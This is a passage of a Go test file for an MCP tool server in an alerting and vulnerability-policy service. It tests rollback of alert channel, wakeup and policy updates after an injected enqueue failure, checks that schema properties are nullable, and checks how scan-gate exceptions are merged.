			t.Fatalf("update error = %q isError = %v", text, isErr)
		}
		probe.mu.Lock()
		enqueueErr, rollbackErr := probe.enqueueCtxErr, probe.rollbackCtxErr
		probe.mu.Unlock()
		if enqueueErr != nil || rollbackErr != nil {
			t.Fatalf("stage ctx err = %v, rollback ctx err = %v", enqueueErr, rollbackErr)
		}
		stored, err := st.GetAlertChannel(ctx, models.DefaultWorkspaceID, channelID)
		if err != nil {
			t.Fatalf("load alert channel: %v", err)
		}
		if stored.MinSeverity != models.SeverityHigh {
			t.Fatalf("alert channel rollback min_severity = %q, want high", stored.MinSeverity)
		}
	})

	t.Run("wakeup", func(t *testing.T) {
		t.Parallel()
		s, st, a := newTestServer(t)
		probe := &mcpRouteProbeStore{Store: st}
		s.store = probe
		ctx := context.Background()
		writer := createKey(t, a, "rollback-wakeup-writer", auth.ScopeRead, auth.ScopeWrite)
		result, text, isErr := callTool(t, s, writer, "upsert_wakeup", map[string]any{
			"name": "rollback-wakeup", "target_type": "agent_webhook", "min_severity": "high",
			"config": map[string]string{"url": "https://example.com/wakeup"},
		})
		if isErr {
			t.Fatalf("create wakeup error: %s", text)
		}
		wakeupID := asMap(t, result["wakeup"])["id"].(string)
		reqCtx, cancel := context.WithCancel(ctx)
		defer cancel()
		probe.armRollback(cancel)
		_, text, isErr = callToolWithContext(t, reqCtx, s, writer, "upsert_wakeup", map[string]any{
			"id": wakeupID, "name": "rollback-wakeup", "target_type": "agent_webhook", "min_severity": "critical",
			"config": map[string]string{"url": "https://example.com/wakeup"},
		})
		if !isErr || !strings.Contains(text, "injected route recheck enqueue failure") {
			t.Fatalf("update error = %q isError = %v", text, isErr)
		}
		probe.mu.Lock()
		enqueueErr, rollbackErr := probe.enqueueCtxErr, probe.rollbackCtxErr
		probe.mu.Unlock()
		if enqueueErr != nil || rollbackErr != nil {
			t.Fatalf("stage ctx err = %v, rollback ctx err = %v", enqueueErr, rollbackErr)
		}
		stored, err := st.GetAgentWakeup(ctx, models.DefaultWorkspaceID, wakeupID)
		if err != nil {
			t.Fatalf("load wakeup: %v", err)
		}
		if stored.MinSeverity != models.SeverityHigh {
			t.Fatalf("wakeup rollback min_severity = %q, want high", stored.MinSeverity)
		}
	})

	t.Run("policy floor", func(t *testing.T) {
		t.Parallel()
		s, st, a := newTestServer(t)
		probe := &mcpRouteProbeStore{Store: st}
		s.store = probe
		ctx := context.Background()
		writer := createKey(t, a, "rollback-policy-writer", auth.ScopeRead, auth.ScopeWrite)
		_, text, isErr := callTool(t, s, writer, "update_policy", map[string]any{
			"enforce_min_alert_severity": true, "min_alert_severity": "critical",
		})
		if isErr {
			t.Fatalf("seed policy floor error: %s", text)
		}
		reqCtx, cancel := context.WithCancel(ctx)
		defer cancel()
		probe.armRollback(cancel)
		_, text, isErr = callToolWithContext(t, reqCtx, s, writer, "update_policy", map[string]any{"min_alert_severity": "high"})
		if !isErr || !strings.Contains(text, "injected route recheck enqueue failure") {
			t.Fatalf("policy update error = %q isError = %v", text, isErr)
		}
		probe.mu.Lock()
		enqueueErr, rollbackErr := probe.enqueueCtxErr, probe.rollbackCtxErr
		probe.mu.Unlock()
		if enqueueErr != nil || rollbackErr != nil {
			t.Fatalf("stage ctx err = %v, rollback ctx err = %v", enqueueErr, rollbackErr)
		}
		stored, err := st.GetPolicy(ctx, models.DefaultWorkspaceID)
		if err != nil {
			t.Fatalf("load policy: %v", err)
		}
		if stored.MinAlertSeverity != models.SeverityCritical || !stored.EnforceMinAlertSeverity {
			t.Fatalf("policy rollback = (min=%q enforce=%v), want critical and true", stored.MinAlertSeverity, stored.EnforceMinAlertSeverity)
		}
	})
}

func TestMCPRouteRecheckRollbackClearsFirstHostTags(t *testing.T) {
	t.Parallel()
	t.Run("alert channel", func(t *testing.T) {
		t.Parallel()
		s, st, a := newTestServer(t)
		probe := &mcpRouteProbeStore{Store: st}
		s.store = probe
		ctx := context.Background()
		writer := createKey(t, a, "rollback-channel-tags-writer", auth.ScopeRead, auth.ScopeWrite)
		result, text, isErr := callTool(t, s, writer, "upsert_alert_channel", map[string]any{
			"name": "rollback-channel-tags", "type": "webhook", "enabled": true, "min_severity": "high",
			"config": map[string]string{"url": "https://example.com/hook"},
		})
		if isErr {
			t.Fatalf("create alert channel error: %s", text)
		}
		channelID := asMap(t, result["channel"])["id"].(string)
		reqCtx, cancel := context.WithCancel(ctx)
		defer cancel()
		probe.armRollback(cancel)
		_, text, isErr = callToolWithContext(t, reqCtx, s, writer, "upsert_alert_channel", map[string]any{
			"id": channelID, "name": "rollback-channel-tags", "type": "webhook", "min_severity": "high",
			"host_tags": map[string]string{"env": "prod"},
			"config":    map[string]string{"url": "https://example.com/hook"},
		})
		if !isErr || !strings.Contains(text, "injected route recheck enqueue failure") {
			t.Fatalf("update error = %q isError = %v", text, isErr)
		}
		stored, err := st.GetAlertChannel(ctx, models.DefaultWorkspaceID, channelID)
		if err != nil {
			t.Fatalf("load alert channel: %v", err)
		}
		if len(stored.HostTags) != 0 {
			t.Fatalf("alert channel rollback host_tags = %+v, want empty", stored.HostTags)
		}
	})

	t.Run("wakeup", func(t *testing.T) {
		t.Parallel()
		s, st, a := newTestServer(t)
		probe := &mcpRouteProbeStore{Store: st}
		s.store = probe
		ctx := context.Background()
		writer := createKey(t, a, "rollback-wakeup-tags-writer", auth.ScopeRead, auth.ScopeWrite)
		result, text, isErr := callTool(t, s, writer, "upsert_wakeup", map[string]any{
			"name": "rollback-wakeup-tags", "target_type": "agent_webhook", "min_severity": "high",
			"config": map[string]string{"url": "https://example.com/wakeup"},
		})
		if isErr {
			t.Fatalf("create wakeup error: %s", text)
		}
		wakeupID := asMap(t, result["wakeup"])["id"].(string)
		reqCtx, cancel := context.WithCancel(ctx)
		defer cancel()
		probe.armRollback(cancel)
		_, text, isErr = callToolWithContext(t, reqCtx, s, writer, "upsert_wakeup", map[string]any{
			"id": wakeupID, "name": "rollback-wakeup-tags", "target_type": "agent_webhook", "min_severity": "high",
			"host_tags": map[string]string{"env": "prod"},
			"config":    map[string]string{"url": "https://example.com/wakeup"},
		})
		if !isErr || !strings.Contains(text, "injected route recheck enqueue failure") {
			t.Fatalf("update error = %q isError = %v", text, isErr)
		}
		stored, err := st.GetAgentWakeup(ctx, models.DefaultWorkspaceID, wakeupID)
		if err != nil {
			t.Fatalf("load wakeup: %v", err)
		}
		if len(stored.HostTags) != 0 {
			t.Fatalf("wakeup rollback host_tags = %+v, want empty", stored.HostTags)
		}
	})
}

func TestMCPToolsSchemaNullableClearingAndScanGateMerging(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	reader := createKey(t, a, "schema-reader", auth.ScopeRead)

	rec := rpc(t, s, reader, "tools/list", nil)
	if rec.Code != http.StatusOK {
		t.Fatalf("tools/list status = %d, body %s", rec.Code, rec.Body.String())
	}
	env := decodeEnvelope(t, rec)
	if env.Error != nil {
		t.Fatalf("tools/list error: %+v", env.Error)
	}
	var listing struct {
		Tools []struct {
			Name        string         `json:"name"`
			InputSchema map[string]any `json:"inputSchema"`
		} `json:"tools"`
	}
	if err := json.Unmarshal(env.Result, &listing); err != nil {
		t.Fatalf("decode tools/list: %v", err)
	}
	nullableProps := map[string]bool{
		"storm": true, "scan_gate": true, "sla_days": true, "additional_sensitive_ports": true,
		"ssh_failed_threshold": true, "ssh_quiet_hours": true, "max_suppression_hours": true,
		"notification_max_attempts": true, "notification_retry_seconds": true,
		"verification_freshness_minutes": true, "host_tags": true, "categories": true,
		"cooldown_minutes": true, "timeout_seconds": true, "payload_mode": true,
	}
	found := map[string]bool{}
	for _, tool := range listing.Tools {
		props, _ := tool.InputSchema["properties"].(map[string]any)
		for name, raw := range props {
			if !nullableProps[name] {
				continue
			}
			found[name] = true
			prop, ok := raw.(map[string]any)
			if !ok {
				t.Errorf("%s.%s schema is not an object: %T", tool.Name, name, raw)
				continue
			}
			hasNull := false
			switch types := prop["type"].(type) {
			case []any:
				for _, typ := range types {
					if typ == "null" {
						hasNull = true
					}
				}
			case string:
				hasNull = types == "null"
			}
			if !hasNull {
				t.Errorf("%s.%s type = %v, want nullable including null", tool.Name, name, prop["type"])
			}
			if name == "payload_mode" {
				enum, _ := prop["enum"].([]any)
				hasNilEnum := false
				for _, value := range enum {
					if value == nil {
						hasNilEnum = true
					}
				}
				if !hasNilEnum {
					t.Errorf("%s.payload_mode enum = %v, want null entry", tool.Name, prop["enum"])
				}
			}
		}
	}
	for name := range nullableProps {
		if !found[name] {
			t.Errorf("tool schemas missing nullable property %q", name)
		}
	}

	writer := createKey(t, a, "scan-gate-writer", auth.ScopeRead, auth.ScopeWrite)
	result, text, isErr := callTool(t, s, writer, "update_policy", map[string]any{
		"scan_gate": map[string]any{"fail_on": "critical"},
	})
	if isErr {
		t.Fatalf("partial scan_gate update error: %s", text)
	}
	gate := asMap(t, asMap(t, result["policy"])["scan_gate"])
	if gate["fail_on"] != "critical" || gate["fail_on_kev"] != false || gate["fail_on_unknown"] != true {
		t.Fatalf("partial scan_gate merged policy = %+v", gate)
	}

	expires := time.Now().UTC().Add(48 * time.Hour).Truncate(time.Second)
	if _, text, isErr = callTool(t, s, writer, "update_policy", map[string]any{
		"scan_gate": map[string]any{"exceptions": []any{map[string]any{
			"id": "EX-MCP", "rule_id": "CVE-2026-0001", "package_name": "openssl", "ecosystem": "rpm",
			"reason": "risk accepted", "expires_at": expires,
		}}},
	}); isErr {
		t.Fatalf("scan_gate exception update error: %s", text)
	}
	stored, err := st.GetPolicy(context.Background(), models.DefaultWorkspaceID)
	if err != nil {
		t.Fatalf("get policy: %v", err)
	}
	if stored.ScanGate == nil || len(stored.ScanGate.Exceptions) != 1 || !stored.ScanGate.FailOnUnknown {
		t.Fatalf("stored scan_gate with exception = %+v", stored.ScanGate)
	}
	if _, text, isErr = callTool(t, s, writer, "update_policy", map[string]any{
		"scan_gate": map[string]any{"fail_on": "high"},
	}); isErr {
		t.Fatalf("partial scan_gate patch after exception error: %s", text)
	}
	stored, err = st.GetPolicy(context.Background(), models.DefaultWorkspaceID)
	if err != nil {
		t.Fatalf("get policy after partial patch: %v", err)
	}
	if stored.ScanGate == nil || stored.ScanGate.FailOn != models.SeverityHigh || len(stored.ScanGate.Exceptions) != 1 {
		t.Fatalf("partial scan_gate clobbered exceptions: %+v", stored.ScanGate)
	}
	if _, text, isErr = callTool(t, s, writer, "update_policy", map[string]any{
		"scan_gate": map[string]any{"exceptions": []any{}},
	}); isErr {
		t.Fatalf("clear scan_gate exceptions error: %s", text)
	}
	stored, err = st.GetPolicy(context.Background(), models.DefaultWorkspaceID)
	if err != nil {
		t.Fatalf("get policy after clear: %v", err)
	}
	if stored.ScanGate == nil || len(stored.ScanGate.Exceptions) != 0 || stored.ScanGate.FailOn != models.SeverityHigh {
		t.Fatalf("clear exceptions result = %+v", stored.ScanGate)
	}

	expired := models.ScanException{
		ID: "EX-OLD", RuleID: "CVE-2026-0001", PackageName: "openssl", Ecosystem: "rpm", Reason: "expired risk",
		ExpiresAt: time.Now().UTC().Add(-time.Hour),
	}
	stored.ScanGate = &models.ScanGatePolicy{FailOn: models.SeverityCritical, FailOnKEV: false, FailOnUnknown: true, Exceptions: []models.ScanException{expired}}
	if err := st.UpsertPolicy(context.Background(), *stored); err != nil {
		t.Fatalf("seed expired scan exception: %v", err)
	}
	if _, text, isErr = callTool(t, s, writer, "update_policy", map[string]any{
		"scan_gate": map[string]any{"fail_on": "medium"},
	}); isErr {
		t.Fatalf("patch fail_on with inherited expired exception error: %s", text)
	}
	stored, err = st.GetPolicy(context.Background(), models.DefaultWorkspaceID)
	if err != nil {
		t.Fatalf("get policy after expired exception patch: %v", err)
	}
	if stored.ScanGate == nil || stored.ScanGate.FailOn != models.SeverityMedium || !stored.ScanGate.FailOnUnknown || len(stored.ScanGate.Exceptions) != 1 || stored.ScanGate.Exceptions[0].ID != "EX-OLD" {
		t.Fatalf("inherited expired exception policy = %+v", stored.ScanGate)
	}
}
